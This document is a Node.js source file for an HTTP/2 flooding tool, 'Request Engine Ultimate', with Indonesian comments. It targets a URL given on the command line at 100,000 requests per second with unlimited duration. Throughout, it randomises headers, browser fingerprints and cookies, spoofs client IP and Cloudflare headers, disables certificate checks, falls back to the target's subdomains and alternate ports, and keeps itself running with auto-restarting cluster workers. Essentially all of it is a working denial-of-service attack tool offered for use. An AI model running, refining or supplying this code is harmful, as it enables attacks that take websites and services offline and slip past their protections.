// REQUEST ENGINE ULTIMATE - 100,000 RPS ENGINE
// POWER: MAXIMUM | SPEED: 100K RPS | UNLIMITED DURATION

const net = require('net');
const tls = require('tls');
const http2 = require('http2');
const crypto = require('crypto');
const cluster = require('cluster');
const os = require('os');
const { performance } = require('perf_hooks');

class UltimateRequestEngine {
    constructor(targetUrl, targetRPS = 100000) {
        this.targetUrl = targetUrl;
        this.parsedUrl = new URL(targetUrl);
        this.host = this.parsedUrl.hostname;
        this.port = this.parsedUrl.port || 443;
        this.path = this.parsedUrl.pathname + this.parsedUrl.search;
        this.targetRPS = targetRPS;
        
        // Performance tracking
        this.requestCount = 0;
        this.successCount = 0;
        this.errorCount = 0;
        this.startTime = null;
        this.currentRPS = 0;
        this.peakRPS = 0;
        
        // Connection pools
        this.connections = [];
        this.maxConnections = 2000; // Optimal untuk 100k RPS
        this.connectionPool = new Map();
        
        // Header generation pools
        this.headerPools = this.generateHeaderPools();
        this.fingerprintPool = this.generateFingerprintPool();
        this.cookiePool = this.generateCookiePool();
        this.ipPool = this.generateIPPool();
        
        // HTTP/2 Settings optimal untuk high RPS
        this.http2Settings = {
            enablePush: false,
            initialWindowSize: 10485760, // 10MB window
            maxFrameSize: 16777215,
            maxConcurrentStreams: 1000,
            maxHeaderListSize: 131072,
            headerTableSize: 65536,
            enableConnectProtocol: true
        };
        
        // Load balancing
        this.alternativeHosts = this.generateAlternativeHosts();
        this.currentHostIndex = 0;
        
        console.log(`[ULTIMATE] Target: ${this.host}`);
        console.log(`[ULTIMATE] Target RPS: ${targetRPS.toLocaleString()}`);
        console.log(`[ULTIMATE] Connections: ${this.maxConnections}`);
    }
    
    generateHeaderPools() {
        const pools = [];
        
        // Generate 10,000+ header variations untuk 100k RPS
        for (let i = 0; i < 10000; i++) {
            const acceptValues = [
                'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                'application/json, text/plain, */*',
                'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
                'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'application/javascript, */*;q=0.8',
                'text/css,*/*;q=0.1',
                'image/webp,image/apng,image/*,*/*;q=0.8'
            ];
            
            const encodingValues = [
                'gzip, deflate, br',
                'gzip, deflate',
                'br, gzip, deflate',
                'deflate, gzip',
                'gzip, identity;q=0.5, *;q=0'
            ];
            
            const languageValues = [
                'en-US,en;q=0.9',
                'en-GB,en;q=0.8',
                'id,en-US;q=0.9,en;q=0.8',
                'ms,en-US;q=0.9,en;q=0.8',
                'zh-CN,zh;q=0.9,en;q=0.8',
                'ja,en-US;q=0.9,en;q=0.8'
            ];
            
            const secChUaValues = [
                '"Chromium";v="122", "Not(A:Brand";v="24", "Google Chrome";v="122"',
                '"Microsoft Edge";v="122", "Chromium";v="122", "Not:A-Brand";v="99"',
                '"Google Chrome";v="121", "Chromium";v="121", "Not=A?Brand";v="99"',
                '"Opera";v="107", "Chromium";v="122", "Not:A-Brand";v="99"',
                '"Brave";v="122", "Chromium";v="122", "Not:A-Brand";v="99"'
            ];
            
            const platformValues = [
                '"Windows"',
                '"macOS"',
                '"Linux"',
                '"Android"',
                '"iOS"'
            ];
            
            pools.push({
                accept: acceptValues[i % acceptValues.length],
                encoding: encodingValues[i % encodingValues.length],
                language: languageValues[i % languageValues.length],
                secChUa: secChUaValues[i % secChUaValues.length],
                platform: platformValues[i % platformValues.length],
                dnt: Math.random() > 0.7 ? '1' : undefined,
                'upgrade-insecure-requests': Math.random() > 0.3 ? '1' : undefined,
                'cache-control': Math.random() > 0.5 ? 'no-cache' : 'max-age=0',
                'pragma': Math.random() > 0.7 ? 'no-cache' : undefined
            });
        }
        
        return pools;
    }
    
    generateFingerprintPool() {
        const fingerprints = [];
        
        // Chrome versions
        for (let i = 90; i <= 122; i++) {
            fingerprints.push(`Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${i}.0.0.0 Safari/537.36`);
            fingerprints.push(`Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${i}.0.0.0 Safari/537.36`);
            fingerprints.push(`Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${i}.0.0.0 Safari/537.36`);
        }
        
        // Firefox versions
        for (let i = 100; i <= 122; i++) {
            fingerprints.push(`Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:${i}.0) Gecko/20100101 Firefox/${i}.0`);
            fingerprints.push(`Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:${i}.0) Gecko/20100101 Firefox/${i}.0`);
        }
        
        // Edge versions
        for (let i = 110; i <= 122; i++) {
            fingerprints.push(`Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${i}.0.0.0 Safari/537.36 Edg/${i}.0.0.0`);
        }
        
        // Safari versions
        fingerprints.push('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Safari/605.1.15');
        fingerprints.push('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15');
        
        return fingerprints;
    }
    
    generateCookiePool() {
        const cookies = [];
        const domains = ['google.com', 'facebook.com', 'amazon.com', 'netflix.com', 'spotify.com'];
        
        for (let i = 0; i < 5000; i++) {
            const sessionId = crypto.randomBytes(16).toString('hex');
            const gaId = `GA1.1.${Math.floor(Math.random() * 1000000000)}.${Math.floor(Date.now() / 1000)}`;
            const gid = `GA1.1.${Math.floor(Math.random() * 1000000000)}.${Math.floor(Date.now() / 1000)}`;
            const domain = domains[Math.floor(Math.random() * domains.length)];
            
            cookies.push({
                session: `session_id=${sessionId}`,
                ga: `_ga=${gaId}`,
                gid: `_gid=${gid}`,
                pref: `pref=${crypto.randomBytes(8).toString('hex')}`,
                uuid: `uuid=${crypto.randomUUID()}`,
                tracking: `_tracking_${domain}=${crypto.randomBytes(12).toString('hex')}`
            });
        }
        
        return cookies;
    }
    
    generateIPPool() {
        const ips = [];
        
        // Generate realistic IP ranges
        const ranges = [
            [1, 255], // US
            [2, 255], // Europe
            [3, 255], // Asia
            [4, 255], // South America
            [5, 255], // Africa
            [6, 255], // Australia
            [7, 255], // Russia
            [8, 255]  // China
        ];
        
        for (let i = 0; i < 10000; i++) {
            const range = ranges[i % ranges.length];
            const ip = `${range[0]}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
            ips.push(ip);
        }
        
        return ips;
    }
    
    generateAlternativeHosts() {
        const hosts = [];
        const subdomains = ['www', 'api', 'cdn', 'static', 'assets', 'media', 'img', 'video', 'admin', 'portal'];
        
        for (const sub of subdomains) {
            hosts.push({
                host: `${sub}.${this.host}`,
                port: this.port
            });
        }
        
        // CDN variants
        hosts.push({ host: this.host, port: 80 });
        hosts.push({ host: this.host, port: 8080 });
        hosts.push({ host: this.host, port: 8443 });
        
        return hosts;
    }
    
    generateHeaders() {
        const headerPool = this.headerPools[Math.floor(Math.random() * this.headerPools.length)];
        const fingerprint = this.fingerprintPool[Math.floor(Math.random() * this.fingerprintPool.length)];
        const cookieSet = this.cookiePool[Math.floor(Math.random() * this.cookiePool.length)];
        const clientIP = this.ipPool[Math.floor(Math.random() * this.ipPool.length)];
        
        const timestamp = Date.now();
        const requestId = crypto.randomBytes(8).toString('hex');
        
        // Ultra-realistic headers untuk 100k RPS
        const headers = {
            ':method': Math.random() > 0.8 ? 'POST' : 'GET',
            ':path': this.path + (Math.random() > 0.3 ? `?_=${timestamp}&rid=${requestId}` : ''),
            ':authority': this.host,
            ':scheme': 'https',
            'accept': headerPool.accept,
            'accept-encoding': headerPool.encoding,
            'accept-language': headerPool.language,
            'user-agent': fingerprint,
            'cookie': Object.values(cookieSet).join('; '),
            'x-forwarded-for': clientIP,
            'x-real-ip': clientIP,
            'x-client-ip': clientIP,
            'via': `1.1 ${crypto.randomBytes(4).toString('hex')}.proxy-${Math.floor(Math.random() * 100)}.com`,
            'x-request-id': requestId,
            'x-request-start': timestamp.toString(),
            'x-cache': Math.random() > 0.7 ? 'HIT' : 'MISS',
            'x-cache-hits': Math.floor(Math.random() * 10).toString(),
            'x-amz-cf-id': crypto.randomBytes(16).toString('hex'),
            'cf-ray': `${crypto.randomBytes(8).toString('hex')}-${['SIN', 'LHR', 'JFK', 'NRT'][Math.floor(Math.random() * 4)]}`,
            'cf-connecting-ip': clientIP,
            'cf-ipcountry': ['US', 'GB', 'ID', 'SG', 'JP', 'AU'][Math.floor(Math.random() * 6)],
            'cf-visitor': '{"scheme":"https"}',
            'cdn-loop': 'cloudflare',
            'x-forwarded-proto': 'https',
            'x-forwarded-port': '443',
            'x-forwarded-host': this.host,
            'x-forwarded-server': `server-${Math.floor(Math.random() * 100)}.${this.host}`,
            'x-hacker': Math.random() > 0.9 ? 'true' : undefined,
            'save-data': Math.random() > 0.8 ? 'on' : undefined,
            'viewport-width': Math.floor(Math.random() * 1000) + 1000,
            'dpr': (Math.random() * 2 + 1).toFixed(1),
            'device-memory': Math.pow(2, Math.floor(Math.random() * 5)),
            'ect': ['4g', '3g', '2g'][Math.floor(Math.random() * 3)],
            'rtt': Math.floor(Math.random() * 200) + 50,
            'downlink': (Math.random() * 10 + 1).toFixed(1),
            'priority': 'u=0, i',
            'early-data': Math.random() > 0.9 ? '1' : undefined,
            'purpose': 'prefetch',
            'sec-ch-ua': headerPool.secChUa,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': headerPool.platform,
            'sec-ch-ua-platform-version': Math.random() > 0.5 ? '"15.0.0"' : '"10.0.0"',
            'sec-ch-ua-arch': Math.random() > 0.5 ? '"x86"' : '"arm64"',
            'sec-ch-ua-bitness': Math.random() > 0.5 ? '"64"' : '"32"',
            'sec-ch-ua-model': Math.random() > 0.9 ? '""' : undefined,
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': Math.random() > 0.5 ? 'none' : 'cross-site',
            'sec-fetch-user': '?1',
            'sec-gpc': Math.random() > 0.7 ? '1' : undefined,
            'te': 'trailers'
        };
        
        // Add random extra headers untuk variasi
        if (Math.random() > 0.5) {
            headers['if-modified-since'] = new Date(Date.now() - Math.random() * 86400000).toUTCString();
        }
        
        if (Math.random() > 0.7) {
            headers['if-none-match'] = `"${crypto.randomBytes(8).toString('hex')}"`;
        }
        
        if (Math.random() > 0.8) {
            headers['range'] = `bytes=${Math.floor(Math.random() * 1000)}-${Math.floor(Math.random() * 2000) + 1000}`;
        }
        
        return headers;
    }
    
    async createUltimateConnection() {
        const tlsOptions = {
            host: this.host,
            port: this.port,
            servername: this.host,
            ciphers: 'TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_128_GCM_SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256',
            honorCipherOrder: true,
            minVersion: 'TLSv1.2',
            maxVersion: 'TLSv1.3',
            rejectUnauthorized: false,
            sessionTimeout: 600,
            sessionIdContext: crypto.randomBytes(16).toString('hex')
        };
        
        return new Promise((resolve) => {
            const socket = tls.connect(tlsOptions);
            
            socket.once('secureConnect', () => {
                const client = http2.connect(`https://${this.host}:${this.port}`, {
                    createConnection: () => socket,
                    settings: this.http2Settings,
                    peerMaxConcurrentStreams: 1000
                });
                
                resolve(client);
            });
            
            socket.once('error', () => {
                // Fallback ke next host
                this.currentHostIndex = (this.currentHostIndex + 1) % this.alternativeHosts.length;
                const alt = this.alternativeHosts[this.currentHostIndex];
                this.host = alt.host;
                this.port = alt.port;
                resolve(null);
            });
        });
    }
    
    async sendUltimateRequest(client) {
        return new Promise((resolve) => {
            const headers = this.generateHeaders();
            const stream = client.request(headers);
            
            let statusCode = 0;
            let responseHeaders = {};
            
            stream.on('response', (headers) => {
                statusCode = headers[':status'];
                responseHeaders = headers;
            });
            
            stream.on('end', () => {
                this.successCount++;
                this.requestCount++;
                resolve({ statusCode, success: true });
                stream.close();
            });
            
            stream.on('error', () => {
                this.errorCount++;
                this.requestCount++;
                resolve({ statusCode: 0, success: false });
            });
            
            // Don't wait for response, just send
            stream.end();
            
            // Ultra-fast timeout
            setTimeout(() => {
                if (!statusCode) {
                    stream.close();
                    resolve({ statusCode: 0, success: false });
                }
            }, 100);
        });
    }
    
    async connectionWorker(workerId) {
        let client = await this.createUltimateConnection();
        
        if (!client) return;
        
        this.connections.push(client);
        
        // Send requests as fast as possible
        const sendBatch = async () => {
            if (!this.running) return;
            
            // Pipeline requests
            const batchSize = 100;
            const promises = [];
            
            for (let i = 0; i < batchSize && this.running; i++) {
                promises.push(this.sendUltimateRequest(client));
            }
            
            await Promise.all(promises);
            
            // Check if connection still alive
            if (client && !client.destroyed && this.running) {
                setImmediate(sendBatch);
            }
        };
        
        sendBatch();
    }
    
    start() {
        if (this.running) return;
        
        this.running = true;
        this.startTime = Date.now();
        
        console.log(`\n🚀 ULTIMATE REQUEST ENGINE STARTING 🚀`);
        console.log(`========================================`);
        console.log(`Target: ${this.host}`);
        console.log(`Target RPS: ${this.targetRPS.toLocaleString()}`);
        console.log(`Connections: ${this.maxConnections}`);
        console.log(`Header Variations: ${this.headerPools.length.toLocaleString()}`);
        console.log(`Fingerprints: ${this.fingerprintPool.length}`);
        console.log(`IP Pool: ${this.ipPool.length}`);
        console.log(`========================================\n`);
        
        // Start connections
        for (let i = 0; i < this.maxConnections; i++) {
            this.connectionWorker(i);
        }
        
        // Monitor RPS
        this.monitorRPS();
    }
    
    monitorRPS() {
        const interval = 1000; // 1 second
        let lastCount = 0;
        let lastTime = Date.now();
        
        const monitor = setInterval(() => {
            if (!this.running) {
                clearInterval(monitor);
                return;
            }
            
            const now = Date.now();
            const elapsed = (now - lastTime) / 1000;
            const newRequests = this.requestCount - lastCount;
            const rps = Math.round(newRequests / elapsed);
            
            this.currentRPS = rps;
            
            if (rps > this.peakRPS) {
                this.peakRPS = rps;
            }
            
            const successRate = this.successCount > 0 
                ? ((this.successCount / this.requestCount) * 100).toFixed(2)
                : '0.00';
            
            console.log(`\n📊 RPS: ${rps.toLocaleString()}/s | Total: ${this.requestCount.toLocaleString()} | Peak: ${this.peakRPS.toLocaleString()}/s`);
            console.log(`✅ Success: ${this.successCount.toLocaleString()} (${successRate}%) | ❌ Errors: ${this.errorCount.toLocaleString()}`);
            
            // Auto-adjust untuk maintain 100k RPS
            if (rps < this.targetRPS * 0.9) {
                // Add more connections
                const needed = Math.ceil((this.targetRPS - rps) / 1000);
                for (let i = 0; i < needed && this.connections.length < 5000; i++) {
                    this.connectionWorker(this.connections.length);
                }
                console.log(`[+] Adding ${needed} connections to boost RPS`);
            }
            
            lastCount = this.requestCount;
            lastTime = now;
            
        }, interval);
    }
    
    stop() {
        this.running = false;
        const duration = (Date.now() - this.startTime) / 1000;
        
        console.log(`\n🛑 ENGINE STOPPED`);
        console.log(`========================================`);
        console.log(`Total Requests: ${this.requestCount.toLocaleString()}`);
        console.log(`Successful: ${this.successCount.toLocaleString()}`);
        console.log(`Errors: ${this.errorCount.toLocaleString()}`);
        console.log(`Average RPS: ${Math.round(this.requestCount / duration).toLocaleString()}`);
        console.log(`Peak RPS: ${this.peakRPS.toLocaleString()}`);
        console.log(`Duration: ${duration.toFixed(2)} seconds`);
        console.log(`========================================\n`);
        
        // Close connections
        this.connections.forEach(conn => {
            if (conn && !conn.destroyed) {
                conn.close();
            }
        });
    }
}

// CLUSTER MODE UNTUK 100K RPS
if (cluster.isMaster) {
    const numCPUs = os.cpus().length;
    const targetRPS = 100000;
    const workers = Math.min(numCPUs, 16); // Max 16 workers untuk optimal
    
    console.log(`\n🔥 ULTIMATE 100K RPS ENGINE - CLUSTER MODE 🔥`);
    console.log(`CPUs: ${numCPUs} | Workers: ${workers}`);
    console.log(`Target: ${process.argv[2]}`);
    console.log(`Target RPS: ${targetRPS.toLocaleString()}`);
    console.log(`========================================\n`);
    
    // Calculate RPS per worker
    const rpsPerWorker = Math.ceil(targetRPS / workers);
    
    for (let i = 0; i < workers; i++) {
        const worker = cluster.fork();
        worker.send({
            target: process.argv[2],
            targetRPS: rpsPerWorker,
            workerId: i,
            totalWorkers: workers
        });
    }
    
    let totalRequests = 0;
    let totalSuccess = 0;
    let totalErrors = 0;
    let peakRPS = 0;
    
    cluster.on('message', (worker, message) => {
        if (message.type === 'stats') {
            totalRequests += message.requests;
            totalSuccess += message.success;
            totalErrors += message.errors;
            
            if (message.currentRPS > peakRPS) {
                peakRPS = message.currentRPS;
            }
            
            console.log(`[Worker ${worker.id}] RPS: ${message.currentRPS}/s | Total: ${message.requests} | Success: ${message.success} | Errors: ${message.errors}`);
        }
    });
    
    // Global monitor
    setInterval(() => {
        console.log(`\n🌍 GLOBAL STATS:`);
        console.log(`Total Requests: ${totalRequests.toLocaleString()}`);
        console.log(`Total Success: ${totalSuccess.toLocaleString()}`);
        console.log(`Total Errors: ${totalErrors.toLocaleString()}`);
        console.log(`Peak RPS: ${peakRPS.toLocaleString()}/s`);
        console.log(`Active Workers: ${Object.keys(cluster.workers).length}`);
        console.log(`========================================\n`);
    }, 5000);
    
    cluster.on('exit', (worker) => {
        console.log(`Worker ${worker.id} died, restarting...`);
        const newWorker = cluster.fork();
        newWorker.send({
            target: process.argv[2],
            targetRPS: rpsPerWorker,
            workerId: parseInt(worker.id)
        });
    });
    
} else {
    // Worker process
    process.on('message', (config) => {
        const engine = new UltimateRequestEngine(config.target, config.targetRPS);
        
        // Send stats every second
        setInterval(() => {
            process.send({
                type: 'stats',
                requests: engine.requestCount,
                success: engine.successCount,
                errors: engine.errorCount,
                currentRPS: engine.currentRPS,
                peakRPS: engine.peakRPS
            });
        }, 1000);
        
        engine.start();
    });
}

// SINGLE MODE EXECUTION
if (require.main === module && !cluster.isWorker) {
    const target = process.argv[2] || '';
    const engine = new UltimateRequestEngine(target, 100000);
    
    process.on('SIGINT', () => {
        engine.stop();
        process.exit();
    });
    
    engine.start();
}